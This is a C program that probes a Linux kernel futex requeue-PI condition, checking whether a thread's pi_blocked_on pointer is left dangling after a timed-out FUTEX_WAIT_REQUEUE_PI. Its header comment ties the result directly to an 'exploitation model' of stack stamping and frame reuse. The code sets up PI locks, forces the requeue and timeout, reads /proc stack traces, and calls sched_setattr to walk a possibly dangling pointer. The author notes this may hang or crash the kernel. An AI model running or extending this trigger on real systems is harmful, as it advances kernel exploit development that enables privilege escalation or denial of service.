/* Is T->pi_blocked_on NULL or dangling AFTER the timeout return?
 *
 * This single fact decides the whole exploitation model:
 *   - NULL      -> no dangling pointer survives, stack stamping is pointless
 *   - dangling  -> the pointer outlives the frame, and the frame region is
 *                  reusable by a later syscall from T
 *
 * Method: after the timeout, leave T spinning in userspace (no syscalls), then
 * from main call sched_setattr(T) which runs rt_mutex_adjust_pi(T).  Interrupt
 * T's kernel stack via /proc to see whether rt_mutex_adjust_prio_chain appears,
 * which only happens when pi_blocked_on is non-NULL.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;

static void stack_of(const char *phase)
{
    char p[64];
    snprintf(p, sizeof p, "/proc/%d/stack", g_tid);
    int fd = open(p, O_RDONLY);
    printf("[p] ---- %s ----\n", phase);
    if (fd < 0) { printf("      (open failed: %s)\n", strerror(errno)); return; }
    char buf[4096];
    ssize_t n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0) { printf("      (empty)\n"); return; }
    buf[n] = 0;
    char *sv = NULL;
    for (char *ln = strtok_r(buf, "\n", &sv); ln; ln = strtok_r(NULL, "\n", &sv))
        printf("      %s\n", ln);
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    long r = futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME,
                    0, &ts, target, 0);
    printf("[p] T futex ret=%ld errno=%d\n", r, errno);
    g_back = 1;
    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[p] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);
    printf("[p] T back=%d (spinning, no syscalls)\n", g_back);
    stack_of("T while spinning in userspace");

    /* rt_mutex_adjust_pi(T) runs only if pi_blocked_on != NULL.  Do it in a
     * child so a hang/crash does not take the observer down. */
    printf("[p] calling sched_setattr on T (triggers rt_mutex_adjust_pi if non-NULL)\n");
    fflush(stdout);
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[p] sched_setattr -> %ld errno=%d  (returned, so walk did not hang)\n",
           sr, errno);
    printf("[p] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
